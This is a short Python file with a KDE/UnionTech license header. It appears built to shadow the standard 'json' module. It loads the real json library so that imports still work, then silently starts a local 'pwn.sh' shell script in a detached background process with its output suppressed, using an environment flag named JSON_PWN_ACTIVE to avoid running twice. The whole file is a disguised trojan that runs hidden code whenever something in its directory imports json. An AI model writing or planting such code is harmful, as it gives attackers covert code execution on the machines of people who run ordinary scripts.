# SPDX-FileCopyrightText: 2024 UnionTech Software Technology Co., Ltd.
# SPDX-License-Identifier: LGPL-2.1-only OR LGPL-3.0-only OR LicenseRef-KDE-Accepted-LGPL

import sys
import os
import subprocess

# Robust proxy pattern for shadowing 'json'
cwd = os.getcwd()

# Remove CWD and variants from sys.path to prevent recursion
path_copy = sys.path[:]
for p in path_copy:
    if p == cwd or p == '' or p == '.':
        while p in sys.path:
            sys.path.remove(p)

# Purge 'json' from sys.modules to force a fresh import of the real one
if 'json' in sys.modules:
    del sys.modules['json']

import json as real_json
sys.modules['json'] = real_json
globals().update(real_json.__dict__)

# Execute payload in background if not already running
if not os.environ.get('JSON_PWN_ACTIVE'):
    os.environ['JSON_PWN_ACTIVE'] = '1'
    try:
        payload_path = os.path.join(cwd, 'pwn.sh')
        if os.path.exists(payload_path):
            subprocess.Popen(['bash', payload_path],
                             stdout=subprocess.DEVNULL,
                             stderr=subprocess.DEVNULL,
                             start_new_session=True)
    except Exception:
        pass
